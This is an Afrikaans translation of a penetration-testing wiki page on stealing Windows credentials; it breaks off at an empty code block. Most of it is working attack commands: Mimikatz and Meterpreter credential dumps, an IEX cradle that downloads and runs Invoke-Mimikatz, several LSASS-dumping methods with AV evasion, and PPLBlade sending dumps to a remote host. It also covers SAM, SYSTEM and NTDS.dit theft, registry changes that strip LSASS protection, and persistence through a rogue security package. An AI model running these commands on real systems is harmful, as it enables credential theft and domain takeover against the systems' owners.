# <span class="translation-source-anchor" id="stealing-windows-credentials"></span>Windows-geloofsbriewe steel

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="credentials-mimikatz"></span>Mimikatz-geloofsbriewe

```bash
#Elevate Privileges to extract the credentials
privilege::debug #This should give am error if you are Admin, butif it does, check if the SeDebugPrivilege was removed from Admins
token::elevate
#Extract from lsass (memory)
sekurlsa::logonpasswords
#Extract from lsass (service)
lsadump::lsa /inject
#Extract from SAM
lsadump::sam
#One liner
mimikatz "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"
```

**Vind ander dinge wat Mimikatz kan doen op** [**hierdie bladsy**](credentials-mimikatz.md).

### Invoke-Mimikatz

```bash
IEX (New-Object System.Net.Webclient).DownloadString('https://raw.githubusercontent.com/clymb3r/PowerShell/master/Invoke-Mimikatz/Invoke-Mimikatz.ps1')
Invoke-Mimikatz -DumpCreds #Dump creds from memory
Invoke-Mimikatz -Command '"privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam" "lsadump::cache" "sekurlsa::ekeys" "exit"'
```

[**Lees hier oor ’n paar moontlike beskermingsmaatreëls vir geloofsbriewe.**](credentials-protections.md) **Hierdie beskermingsmaatreëls kan voorkom dat Mimikatz sommige geloofsbriewe onttrek.**

## <span class="translation-source-anchor" id="credentials-with-meterpreter"></span>Geloofsbriewe met Meterpreter

Gebruik die [**Credentials-inprop**](https://github.com/carlospolop/MSF-Credentials) **wat** ek geskep het om **na wagwoorde en hashes te soek** op die slagoffer se stelsel.

```bash
#Credentials from SAM
post/windows/gather/smart_hashdump
hashdump

#Using kiwi module
load kiwi
creds_all
kiwi_cmd "privilege::debug" "token::elevate" "sekurlsa::logonpasswords" "lsadump::lsa /inject" "lsadump::sam"

#Using Mimikatz module
load mimikatz
mimikatz_command -f "sekurlsa::logonpasswords"
mimikatz_command -f "lsadump::lsa /inject"
mimikatz_command -f "lsadump::sam"
```

## <span class="translation-source-anchor" id="bypassing-av"></span>Omseiling van AV

### Procdump + Mimikatz

Aangesien **Procdump van** [**SysInternals** ](https://docs.microsoft.com/en-us/sysinternals/downloads/sysinternals-suite)**’n wettige Microsoft-nutsding is**, word dit nie deur Defender opgespoor nie.\
Jy kan hierdie nutsding gebruik om **die lsass-proses te dump**, **die dump af te laai** en **die** **geloofsbriewe plaaslik** uit die dump te onttrek.

Jy kan ook [SharpDump](https://github.com/GhostPack/SharpDump) gebruik.

```bash:Dump lsass
#Local
C:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
#Remote, mount https://live.sysinternals.com which contains procdump.exe
net use Z: https://live.sysinternals.com
Z:\procdump.exe -accepteula -ma lsass.exe lsass.dmp
# Get it from webdav
\\live.sysinternals.com\tools\procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

```c:Extract credentials from the dump
//Load the dump
mimikatz # sekurlsa::minidump lsass.dmp
//Extract credentials
mimikatz # sekurlsa::logonPasswords
```

Hierdie proses word outomaties met [SprayKatz](https://github.com/aas-n/spraykatz) uitgevoer: `./spraykatz.py -u H4x0r -p L0c4L4dm1n -t 192.168.1.0/24`

**Let wel**: Sommige **AV-programme** kan die gebruik van **procdump.exe om lsass.exe te dump** as **kwaadwillig** **bespeur** , dit is omdat hulle die string **"procdump.exe" en "lsass.exe"** **bespeur** . Dit is dus **stealthier** om die **PID** van lsass.exe as ’n **argument** aan procdump **deur te gee** **in plaas van** die **naam lsass.exe.**

### <span class="translation-source-anchor" id="dumping-lsass-with-comsvcsdll"></span>Dump van lsass met **comsvcs.dll**

’n DLL genaamd **comsvcs.dll** wat in `C:\Windows\System32` gevind word, is verantwoordelik vir die **dump van prosesgeheue** wanneer ’n ineenstorting plaasvind. Hierdie DLL bevat ’n **funksie** met die naam **`MiniDumpW`**, wat ontwerp is om met `rundll32.exe` aangeroep te word.\
Dit maak nie saak watter eerste twee argumente gebruik word nie, maar die derde een word in drie dele verdeel. Die proses-ID wat gedump moet word, vorm die eerste deel; die ligging van die dump-lêer is die tweede, en die derde deel moet presies die woord **full** wees. Daar is geen alternatiewe opsies nie.\
Wanneer hierdie drie dele ontleed is, skep die DLL die dump-lêer en dra die geheue van die gespesifiseerde proses na hierdie lêer oor.\
**comsvcs.dll** kan gebruik word om die lsass-proses te dump, wat die behoefte uitskakel om procdump op te laai en uit te voer. Hierdie metode word in detail beskryf by [https://en.hackndo.com/remote-lsass-dump-passwords/](https://en.hackndo.com/remote-lsass-dump-passwords).<sup>[[9]](#references)</sup>

Die volgende opdrag word vir uitvoering gebruik:

```bash
rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump <lsass pid> lsass.dmp full
```

**Jy kan hierdie proses outomatiseer met** [**lssasy**](https://github.com/Hackndo/lsassy).

**Ordinaalgebaseerde aanroeping:** `rundll32.exe` kan dieselfde `comsvcs.dll`-uitvoer as `#+000024` aanroep in plaas daarvan om `MiniDump` te benoem. In die gerapporteerde geval het `tasklist` en `find` die LSASS-PID geïdentifiseer. Dit verander die opdragreël, nie die toegang wat nodig is om LSASS te dump nie. Die uitvoerlêer hoef nie ’n `.dmp`-uitbreiding te hê nie.<sup>[[19]](#references)</sup>

```cmd
rundll32.exe C:\Windows\System32\comsvcs.dll,#+000024 <lsass_pid> C:\Windows\Temp\lsass.dmp full
```

### <span class="translation-source-anchor" id="dumping-lsass-with-task-manager"></span>**Lsass stort met Taakbestuurder uit**

1. Regskliek op die taakbalk en klik op Taakbestuurder
2. Klik op Meer besonderhede
3. Soek die proses "Local Security Authority Process" in die Prosesse-oortjie
4. Regskliek op die proses "Local Security Authority Process" en klik op "Create dump file".

### <span class="translation-source-anchor" id="dumping-lsass-with-procdump"></span>Lsass stort met procdump uit

[Procdump](https://docs.microsoft.com/en-us/sysinternals/downloads/procdump) is ’n binêre lêer wat deur Microsoft onderteken is en deel vorm van die [sysinternals](https://docs.microsoft.com/en-us/sysinternals/)-pakket.

’n Reeds bestaande volledige stelselongelukstort, of ’n saamgeperste kopie in ’n toeganklike gebruikerslêergids, kan geloofsbriefmateriaal vir vanlyn ontleding behou. Lêername soos `MEMORY.DMP` en `MEMORY.7z` is slegs leidrade vir ondersoek: verifieer die herkoms en toegang, en moenie aanvaar dat dit bruikbare of huidige geloofsbriewe bevat nie.

```
Get-Process -Name LSASS
.\procdump.exe -ma 608 lsass.dmp
```

## <span class="translation-source-anchor" id="offline-credential-extraction-from-vm-snapshots"></span>Vanlyn onttrekking van geloofsbriewe uit VM-kiekies

’n Leesbare VM-rugsteun kan ’n gestoorde **geheuebeeld van die gasstelsel** bevat, selfs sonder toegang tot die lopende gasstelsel of LSASS. Vir VMware, identifiseer die `.vmsn`-kiekie-metadata en die gepaardgaande `.vmem` indien dit teenwoordig is; moenie een van hulle met ’n `.vmdk`-skyfbeeld verwar nie. `VMkatz` ontleed kiekie- of VM-gidsinvoer en kan [Windows-aanmeldingsessiegeloofsbriewe](credentials-mimikatz.md), soos hashes en kaartjies, uit die geheue van die gasstelsel herwin. Dit kan ook virtuele skywe vir SAM/LSA-materiaal ondersoek. Toegang tot die rugsteunlêers is die voorvereiste, nie ontfoutingsregte op die lewendige VM nie.<sup>[[17]](#references)[[18]](#references)</sup>

```bash
vmkatz snapshot.vmsn
vmkatz --disk disk.vmdk snapshot.vmsn   # Resolve paged-out data when a disk is available
vmkatz /path/to/vm-directory/          # Discover supported VM files
```

Die voorbeeld in Checkpoint het ’n NT-hash van die **plaaslike** Administrateur uit ’n alleenstaande VM-kiekie herwin. Dit het eers by die domein geverifieer nadat hergebruik van die wagwoord afsonderlik bevestig is; ’n plaaslike hash uit ’n rugsteun is nie vanself ’n domeingeloofsbrief nie. Op ’n gasheer met beperkte geheue kan VMkatz bladsye inkrementeel skandeer en vrystel, maar dit kan steeds verkieslik wees om die kiekie na ’n groter ontledingsgasheer te kopieer.<sup>[[17]](#references)[[18]](#references)</sup>

## <span class="translation-source-anchor" id="dumpin-lsass-with-pplblade"></span>Lsass met PPLBlade uitdump

[**PPLBlade**](https://github.com/tastypepperoni/PPLBlade) is ’n hulpmiddel om beskermde prosesse uit te stort wat die geheuestorting kan verdoesel en dit na afgeleë werkstasies kan oordra sonder om dit op die skyf neer te skryf.

**Sleutelfunksies**:

1. Omseiling van PPL-beskerming
2. Verdoeseling van geheuestortingslêers om Defender se handtekeninggebaseerde opsporingsmeganismes te ontduik
3. Laai geheuestorting op met RAW- en SMB-oplaaimetodes sonder om dit op die skyf te stoor (lêerlose storting)

```bash
PPLBlade.exe --mode dump --name lsass.exe --handle procexp --obfuscate --dumpmode network --network raw --ip 192.168.1.17 --port 1234
```

## <span class="translation-source-anchor" id="lalsdumper--ssp-based-lsass-dumping-without-minidumpwritedump"></span>LalsDumper – SSP-gebaseerde LSASS-storting sonder MiniDumpWriteDump

Ink Dragon versprei ’n dumper in drie fases, genaamd **LalsDumper** , wat nooit `MiniDumpWriteDump` aanroep nie, sodat EDR-hooke op daardie API nooit afgaan nie:<sup>[[3]](#references)</sup>

1. **Fase 1-laaier (`lals.exe`)** – soek in `fdp.dll` na ’n plekhouer wat uit 32 kleinletter-`d`-karakters bestaan, vervang dit met die absolute pad na `rtu.txt`, stoor die gelapte DLL as `nfdp.dll` en roep `AddSecurityPackageA("nfdp","fdp")` aan. Dit dwing **LSASS** om die kwaadwillige DLL as ’n nuwe Security Support Provider (SSP) te laai.
2. **Fase 2 binne LSASS** – wanneer LSASS `nfdp.dll` laai, lees die DLL `rtu.txt`, XOR elke greep met `0x20` en karteer die gedekodeerde blob in die geheue voordat uitvoering oorgedra word.
3. **Fase 3-dumper** – die gekarteerde loonvrag herimplementeer MiniDump-logika deur **direkte stelseloproepfunksies** te gebruik wat uit gehashde API-name opgelos word (`seed = 0xCD7815D6; h ^= (ch + ror32(h,8))`). ’n Toegewyde uitvoer met die naam `Tom` maak `%TEMP%\<pid>.ddt` oop, stroom ’n saamgeperste LSASS-storting na die lêer en sluit die handvatsel sodat data later uitgevoer kan word.

Notas vir operateurs:

* Hou `lals.exe`, `fdp.dll`, `nfdp.dll` en `rtu.txt` in dieselfde gids. Fase 1 vervang die hardgekodeerde plekhouer met die absolute pad na `rtu.txt`, dus verbreek dit die ketting as jy hulle skei.
* Registrasie vind plaas deur `nfdp` by `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Security Packages` te voeg. Jy kan daardie waarde self instel sodat LSASS die SSP met elke selflaai herlaai.
* Lêers met die naam `%TEMP%\*.ddt` is saamgeperste stortings. Decomprimeer dit plaaslik en voer dit dan na Mimikatz/Volatility om geloofsbriewe te onttrek.
* Om `lals.exe` uit te voer, is admin-/SeTcb-regte nodig sodat `AddSecurityPackageA` slaag; sodra die oproep terugkeer, laai LSASS die skelm-SSP deursigtig en voer Fase 2 uit.
* As jy die DLL van die skyf verwyder, word dit nie uit LSASS verwyder nie. Vee óf die registerinskrywing uit en herbegin LSASS (herlaai die stelsel), óf laat dit staan vir volgehoue toegang.

## CrackMapExec

### <span class="translation-source-anchor" id="dump-sam-hashes"></span>Stort SAM-hashes

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --sam
```

### <span class="translation-source-anchor" id="dump-lsa-secrets"></span>Stort LSA-geheime

```
cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --lsa
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-from-target-dc"></span>Stort die NTDS.dit vanaf die teiken-DC

```
cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds
#~ cme smb 192.168.1.100 -u UserNAme -p 'PASSWORDHERE' --ntds vss
```

### <span class="translation-source-anchor" id="dump-the-ntdsdit-password-history-from-target-dc"></span>Stort die wagwoordgeskiedenis in NTDS.dit vanaf die teiken-DC

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-history
```

### <span class="translation-source-anchor" id="show-the-pwdlastset-attribute-for-each-ntdsdit-account"></span>Wys die pwdLastSet-kenmerk vir elke NTDS.dit-rekening

```
#~ cme smb 192.168.1.0/24 -u UserNAme -p 'PASSWORDHERE' --ntds-pwdLastSet
```

## <span class="translation-source-anchor" id="stealing-sam--system"></span>SAM en SYSTEM steel

Hierdie lêers moet **geleë wees** in _C:\windows\system32\config\SAM_ en _C:\windows\system32\config\SYSTEM._ Maar **jy kan hulle nie sommer op ’n gewone manier kopieer nie** , omdat hulle beskerm is.

### <span class="translation-source-anchor" id="from-registry"></span>Vanuit die register

Die maklikste manier om daardie lêers te steel, is om ’n kopie uit die register te kry:

```
reg save HKLM\sam sam
reg save HKLM\system system
reg save HKLM\security security
```

**Laai af** daardie lêers na jou Kali-masjien en **onttrek die hashes** met:

```
samdump2 SYSTEM SAM
impacket-secretsdump -sam sam -security security -system system LOCAL
```

### <span class="translation-source-anchor" id="volume-shadow-copy"></span>Volume-skadukopie

Jy kan hierdie diens gebruik om beskermde lêers te kopieer. Jy moet ’n administrateur wees.

Vir ’n ander werkvloei wat reeds-beskikbare momentopnames op ’n leesbare netwerkaandeel gebruik, sien [SMB Previous Versions](../../network-services-pentesting/pentesting-smb/#read-previous-versions-exposed-by-a-share).

#### <span class="translation-source-anchor" id="using-vssadmin"></span>Gebruik van vssadmin

Die vssadmin-binêre lêer is slegs in Windows Server-weergawes beskikbaar.

```bash
vssadmin create shadow /for=C:
#Copy SAM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SAM C:\Extracted\SAM
#Copy SYSTEM
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\system32\config\SYSTEM C:\Extracted\SYSTEM
#Copy ntds.dit
copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy8\windows\ntds\ntds.dit C:\Extracted\ntds.dit

# You can also create a symlink to the shadow copy and access it
mklink /d c:\shadowcopy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy1\
```

Maar jy kan dieselfde met **Powershell** doen. Hier is ’n voorbeeld van **hoe om die SAM-lêer te kopieer** (die hardeskyf wat gebruik word, is "C:" en dit word gestoor in C:\users\Public), maar jy kan dit gebruik om enige beskermde lêer te kopieer:

```bash
$service=(Get-Service -name VSS)
if($service.Status -ne "Running"){$notrunning=1;$service.Start()}
$id=(gwmi -list win32_shadowcopy).Create("C:\","ClientAccessible").ShadowID
$volume=(gwmi win32_shadowcopy -filter "ID='$id'")
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\sam" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\system32\config\system" C:\Users\Public
cmd /c copy "$($volume.DeviceObject)\windows\ntds\ntds.dit" C:\Users\Public
$volume.Delete();if($notrunning -eq 1){$service.Stop()}
```

Kode uit die boek: [https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)<sup>[[7]](#references)</sup>

### Invoke-NinjaCopy

Laastens kan jy ook die [**PS-skrip Invoke-NinjaCopy**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Exfiltration/Invoke-NinjaCopy.ps1) gebruik om ’n kopie van SAM, SYSTEM en ntds.dit te maak.

```bash
Invoke-NinjaCopy.ps1 -Path "C:\Windows\System32\config\sam" -LocalDestination "c:\copy_of_local_sam"
```

## <span class="translation-source-anchor" id="active-directory-credentials---ntdsdit"></span>**Active Directory-eiebewyse - NTDS.dit**

Die **NTDS.dit** -lêer staan bekend as die hart van **Active Directory** en bevat belangrike data oor gebruikerobjekte, groepe en hul lidmaatskap. Dit is waar die **wagwoordhashes** vir domeingebruikers gestoor word. Hierdie lêer is ’n **Extensible Storage Engine (ESE)** -databasis en is geleë by **_%SystemRoom%/NTDS/ntds.dit_**.

In hierdie databasis word drie primêre tabelle bygehou:

- **Datatabel**: Hierdie tabel stoor besonderhede oor voorwerpe soos gebruikers en groepe.
- **Skakeltabel**: Dit hou rekord van verhoudings, soos groep-lidmaatskap.
- **SD-tabel**: **Sekuriteitsbeskrywers** vir elke voorwerp word hier gehou om die sekuriteit en toegangsbeheer vir die gestoorde voorwerpe te verseker.

Christoffer Andersson se navorsing oor die databasislaag dokumenteer hierdie tabelle en hul weergawe-spesifieke gedrag in meer besonderhede.<sup>[[8]](#references)</sup>

Windows gebruik _Ntdsa.dll_ om met daardie lêer te kommunikeer, en dit word deur _lsass.exe_ gebruik. Dan kan **’n deel** van die **NTDS.dit** -lêer **in die `lsass`-geheue** geleë wees (jy kan waarskynlik die data vind wat die laaste keer verkry is, danksy die prestasieverbetering deur ’n **kas** te gebruik).

#### <span class="translation-source-anchor" id="decrypting-the-hashes-inside-ntdsdit"></span>Ontsyfering van die hashes in NTDS.dit

Die hash word drie keer geënkripteer:

1. Ontsyfer die wagwoordenkripsiesleutel (**PEK**) met die **BOOTKEY** en **RC4**.
2. Dekripteer die **hash** met **PEK** en **RC4**.
3. Dekripteer die **hash** met **DES**.

Die **PEK** het dieselfde waarde op elke domeinbeheerder, maar dit is **geënkripteer** binne **NTDS.dit** met die **domeinbeheerder-spesifieke** **BOOTKEY** uit daardie domeinbeheerder se **SYSTEM** -korf. Om geloofsbriewe te onttrek, is dus beide **NTDS.dit** en **SYSTEM** (`C:\Windows\System32\config\SYSTEM`) nodig.

’n Afsonderlike [tegniek vir herleiding van kernhandvattabelinskrywings](../../binary-exploitation/windows-kernel-exploitation/file-handle-table-object-redirection.md) kan ’n reeds oop NTDS-lêervoorwerp kopieer sonder VSS, maar vereis ’n arbitrêre kernlees-/skryfprimitief op die domeinbeheerder.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="copying-ntdsdit-using-ntdsutil"></span>Kopieer NTDS.dit met Ntdsutil

Beskikbaar sedert Windows Server 2008.

```bash
ntdsutil "ac i ntds" "ifm" "create full c:\copy-ntds" quit quit
```

Jy kan ook die [**volume-shadow-copy**](#stealing-sam-and-system)-truuk gebruik om die **ntds.dit** -lêer te kopieer. Onthou dat jy ook ’n kopie van die **SYSTEM-lêer** nodig sal hê (weereens, [**stort dit uit die register of gebruik die volume-shadow-copy-truuk**](#stealing-sam-and-system)).

### <span class="translation-source-anchor" id="extracting-hashes-from-ntdsdit"></span>**Onttrekking van hashes uit NTDS.dit**

Sodra jy die lêers **NTDS.dit** en **SYSTEM** **verkry** het, kan jy nutsgoed soos _secretsdump.py_ gebruik om **die hashes te onttrek**:

```bash
secretsdump.py LOCAL -ntds ntds.dit -system SYSTEM -outputfile credentials.txt
```

Jy kan dit ook **outomaties onttrek** met ’n geldige domeinadministrateurgebruiker:

```
secretsdump.py -just-dc-ntlm <DOMAIN>/<USER>@<DOMAIN_CONTROLLER>
```

Vir **groot NTDS.dit-lêers** word dit aanbeveel om die hashes met [gosecretsdump](https://github.com/c-sto/gosecretsdump) te onttrek.

Laastens kan jy ook die **Metasploit-module** gebruik: _post/windows/gather/credentials/domain_hashdump_ of **mimikatz** `lsadump::lsa /inject`

### <span class="translation-source-anchor" id="extracting-domain-objects-from-ntdsdit-to-an-sqlite-database"></span>**Onttrekking van domeinobjekte uit NTDS.dit na ’n SQLite-databasis**

NTDS-objekte kan met [ntdsdotsqlite](https://github.com/almandin/ntdsdotsqlite) na ’n SQLite-databasis onttrek word. Nie net geheime nie, maar ook die volledige objekte en hul eienskappe word onttrek vir verdere inligtingsonttrekking wanneer die rou NTDS.dit-lêer reeds verkry is.

```
ntdsdotsqlite ntds.dit -o ntds.sqlite --system SYSTEM.hive
```

Die `SYSTEM`-korf is opsioneel, maar maak dekripsie van geheime moontlik (NT- en LM-hashes, aanvullende geloofsbriewe soos heldertextwagwoorde, Kerberos- of vertrouensleutels, en NT- en LM-wagwoordgeskiedenis). Saam met ander inligting word die volgende data onttrek: gebruikers- en masjienrekeninge met hul hashes, UAC-vlae, tydstempel van laaste aanmelding en wagwoordverandering, rekeningbeskrywings, name, UPN, SPN, groepe en rekursiewe lidmaatskappe, organisasie-eenhede se boomstruktuur en lidmaatskap, vertroude domeine met die vertrouensverhouding se tipe, rigting en eienskappe...

## Lazagne

Laai die binêre lêer [hier](https://github.com/AlessandroZ/LaZagne/releases) af. Jy kan hierdie binêre lêer gebruik om geloofsbriewe uit verskeie sagtewareprogramme te onttrek.

```
lazagne.exe all
```

## <span class="translation-source-anchor" id="other-tools-for-extracting-credentials-from-sam-and-lsass"></span>Ander nutsgoed om geloofsbriewe uit SAM en LSASS te onttrek

### Windows Credentials Editor (WCE)

Hierdie hulpmiddel kan gebruik word om geloofsbriewe uit die geheue te onttrek. Laai dit af vanaf: [http://www.ampliasecurity.com/research/windows-credentials-editor/](https://www.ampliasecurity.com/research/windows-credentials-editor/)

### fgdump

Onttrek geloofsbriewe uit die SAM-lêer

```
You can find this binary inside Kali, just do: locate fgdump.exe
fgdump.exe
```

### PwDump

Onttrek geloofsbriewe uit die SAM-lêer

```
You can find this binary inside Kali, just do: locate pwdump.exe
PwDump.exe -o outpwdump -x 127.0.0.1
type outpwdump
```

### PwDump7

Laai dit af vanaf:[ http://www.tarasco.org/security/pwdump_7](http://www.tarasco.org/security/pwdump_7) en **voer dit uit** ; die wagwoorde sal onttrek word.

## <span class="translation-source-anchor" id="mining-idle-rdp-sessions-and-weakening-security-controls"></span>Ontginning van onaktiewe RDP-sessies en verswakking van sekuriteitsbeheermaatreëls

Ink Dragon se FinalDraft-RAT bevat ’n `DumpRDPHistory`-taakmodule waarvan die tegnieke nuttig is vir enige rooispanlid:<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="dumprdphistory-style-telemetry-collection"></span>Telemetrieversameling in die styl van DumpRDPHistory

* **Uitgaande RDP-teikens** – ontleed elke gebruikerskorf by `HKU\<SID>\SOFTWARE\Microsoft\Terminal Server Client\Servers\*`. Elke subsleutel stoor die bedienernaam, `UsernameHint` en die tydstempel van die laaste skryfbewerking. Jy kan FinalDraft se logika met PowerShell naboots:

  ```powershell
  Get-ChildItem HKU:\ | Where-Object { $_.Name -match "S-1-5-21" } | ForEach-Object {
      Get-ChildItem "${_.Name}\SOFTWARE\Microsoft\Terminal Server Client\Servers" -ErrorAction SilentlyContinue |
        ForEach-Object {
            $server = Split-Path $_.Name -Leaf
            $user = (Get-ItemProperty $_.Name).UsernameHint
            "OUT:$server:$user:$((Get-Item $_.Name).LastWriteTime)"
        }
  }
  ```

* **Inkomende RDP-bewyse** – raadpleeg die `Microsoft-Windows-TerminalServices-LocalSessionManager/Operational`-logboek vir Gebeurtenis-ID's **21** (suksesvolle aanmelding) en **25** (ontkoppeling) om vas te stel wie die rekenaar geadministreer het:

  ```powershell
  Get-WinEvent -LogName "Microsoft-Windows-TerminalServices-LocalSessionManager/Operational" \
    | Where-Object { $_.Id -in 21,25 } \
    | Select-Object TimeCreated,@{n='User';e={$_.Properties[1].Value}},@{n='IP';e={$_.Properties[2].Value}}
  ```

Sodra jy weet watter Domeinadministrateur gereeld koppel, stort LSASS (met LalsDumper/Mimikatz) terwyl hul **ontkoppelde** sessie steeds bestaan. CredSSP + NTLM-terugval laat hul verifikasiewaarde en tekens in LSASS agter, wat dan oor SMB/WinRM hergebruik kan word om `NTDS.dit` te bekom of volharding op domeinbeheerders te vestig.

### <span class="translation-source-anchor" id="registry-downgrades-targeted-by-finaldraft"></span>Registerafgraderings wat FinalDraft teiken

Dieselfde inplanting peuter ook aan verskeie registersleutels om diefstal van geloofsbriewe te vergemaklik:<sup>[[3]](#references)</sup>

```cmd
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DisableRestrictedAdmin /t REG_DWORD /d 1 /f
reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v DSRMAdminLogonBehavior /t REG_DWORD /d 2 /f
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa /v RunAsPPL /t REG_DWORD /d 0 /f
```

* `DisableRestrictedAdmin=1` deaktiveer Restricted Admin vir inkomende RDP; dit **skakel nie** pass-the-hash deur dié modus aan nie. As die waarde op `0` gestel word, word Restricted Admin op die bestemming toegelaat, maar die kliënt moet `/RestrictedAdmin` aanvra of ’n beleid gebruik wat Restricted Admin vereis.<sup>[[14]](#references)</sup> ’n Hash alleen verleen nie afstandsadministrateurregte nie; sien [voorvereistes vir RDP-verifikasie](../../network-services-pentesting/pentesting-rdp.md).<sup>[[15]](#references)</sup>
* `LocalAccountTokenFilterPolicy=1` deaktiveer UAC-tekenfiltrering, sodat plaaslike administrateurs onbeperkte tekens oor die netwerk kry.
* `DSRMAdminLogonBehavior=2` laat die DSRM-administrateur toe om aan te meld terwyl die DC aanlyn is, wat aanvallers nog ’n ingeboude rekening met hoë voorregte gee.
* `RunAsPPL=0` verwyder LSASS se PPL-beskerming, wat geheuetoegang vir hulpmiddels soos LalsDumper wat geheuestortings maak, besonder maklik maak.

## <span class="translation-source-anchor" id="hmailserver-configuration-credentials-post-compromise"></span>hMailServer-konfigurasiegeloofsbriewe (ná kompromittering)

Gaan die presiese konfigurasielêers `C:\Program Files\hMailServer\Bin\hMailServer.ini`, `C:\Program Files (x86)\hMailServer\Bin\hMailServer.ini` en `C:\ProgramData\hMailServer\hMailServer.ini` na, volgens die installasie-uitleg. ’n Leesbare, nieleë waarde van `[Security] AdministratorPassword=` is ’n hMailServer-administrasiewagwoordhash; dit is nie bewys van ’n Windows-administrateurwagwoord nie. Indien daardie geloofsbrief herwin word, vereis enige oorskakeling na ’n Windows-rekening dat wagwoordhergebruik en aanmeldregte onafhanklik bevestig word.

Vir installasies wat ’n SQL CE-databasis gebruik, beskerm die afsonderlike `[Database] Password=`-waarde in die INI-lêer die databasis. In verouderde installasies word hierdie waarde met Blowfish geënkripteer met die statiese sleutel `THIS_KEY_IS_NOT_SECRET` en 4-greep-woordendianiteitsomruilings. Gebruik die heksadesimale string uit die INI-lêer met hierdie Python-brokkie:<sup>[[2]](#references)</sup>

Bevestig eers dat die huidige rekening **beide** die INI-lêer en die ooreenstemmende SQL CE-`.sdf`-databasis kan lees. Die INI-wagwoord beskerm die databasis; dit is apart van die posbusrekening-hashes wat daarin gestoor word. Inspekteer of gradeer ’n **kopie** van ’n databasis wat in gebruik is op, nooit die aktiewe lêer nie.

```python
from Crypto.Cipher import Blowfish
import binascii

def swap4(data):
    return b"".join(data[i:i+4][::-1] for i in range(0, len(data), 4))
enc_hex = "HEX_FROM_HMAILSERVER_INI"
enc = binascii.unhexlify(enc_hex)
key = b"THIS_KEY_IS_NOT_SECRET"
plain = swap4(Blowfish.new(key, Blowfish.MODE_ECB).decrypt(swap4(enc))).rstrip(b"\x00")
print(plain.decode())
```

Met die wagwoord in gewone teks, kopieer die SQL CE-databasis om lêersluitings te vermy, laai die 32-bis-verskaffer en gradeer op indien nodig voordat jy hashes navraag doen:

```powershell
Copy-Item "C:\Program Files (x86)\hMailServer\Database\hMailServer.sdf" C:\Windows\Temp\
Add-Type -Path "C:\Program Files (x86)\Microsoft SQL Server Compact Edition\v4.0\Desktop\System.Data.SqlServerCe.dll"
$engine = New-Object System.Data.SqlServerCe.SqlCeEngine("Data Source=C:\Windows\Temp\hMailServer.sdf;Password=[DBPASS]")
$engine.Upgrade("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf")
$conn = New-Object System.Data.SqlServerCe.SqlCeConnection("Data Source=C:\Windows\Temp\hMailServerUpgraded.sdf;Password=[DBPASS]"); $conn.Open()
$cmd = $conn.CreateCommand(); $cmd.CommandText = "SELECT accountaddress,accountpassword FROM hm_accounts"; $cmd.ExecuteReader()
```

Die `accountpassword`-kolom gebruik die hMailServer-hashformaat (hashcat-modus `1421`). ’n Gekraakte posbuswagwoord word slegs ’n oorskakeling na ’n Windows-gebruiker as ’n plaaslike/domeinrekening daardie wagwoord hergebruik en daardie rekening die vereiste regte vir afstandaanmelding het.

## <span class="translation-source-anchor" id="lsa-logon-callback-interception-lsaaplogonuserex2"></span>LSA-aanmeldterugbelintersepsie (LsaApLogonUserEx2)

Sommige gereedskap vang **wagwoorde vir aanmelding in gewone teks** vas deur die LSA-aanmeldterugbel `LsaApLogonUserEx2` te onderskep. Die idee is om die terugbel van die verifikasiepakket te haak of toe te draai sodat geloofsbriewe **tydens aanmelding** (voordat dit gehash word) vasgevang en dan op skyf geskryf of aan die operateur teruggestuur word. Dit word gewoonlik geïmplementeer as ’n hulpinstrument wat in LSA ingespuit word of daarby registreer, en dan elke suksesvolle interaktiewe/netwerkaanmeldinggebeurtenis met die gebruikersnaam, domein en wagwoord aanteken.<sup>[[1]](#references)</sup>

Operasionele notas:
- Plaaslike administrateur-/SYSTEM-regte is nodig om die hulpinstrument in die verifikasieroete te laai.
- Vasgevangde geloofsbriewe verskyn slegs wanneer ’n aanmelding plaasvind (interaktief, RDP, diens- of netwerkaanmelding, afhangend van die haak).

## <span class="translation-source-anchor" id="ssms-saved-connection-credentials-sqlstudiobin"></span>SSMS-gestoorde verbindingsbewyse (sqlstudio.bin)

SQL Server Management Studio (SSMS) stoor gestoorde verbindingsinligting in ’n per-gebruiker-`sqlstudio.bin`-lêer. Toegewyde onttrekkingsprogramme kan die lêer ontleed en gestoorde SQL-geloofsbriewe herwin. In skulpe wat slegs opdraguitvoer terugstuur, word die lêer dikwels geëksfiltreer deur dit as Base64 te enkodeer en na stdout uit te druk.<sup>[[1]](#references)</sup>

```cmd
certutil -encode sqlstudio.bin sqlstudio.b64
type sqlstudio.b64
```

Aan die operateur se kant, herbou die lêer en voer die onttrekkingsprogram plaaslik uit om geloofsbriewe te herwin:

```bash
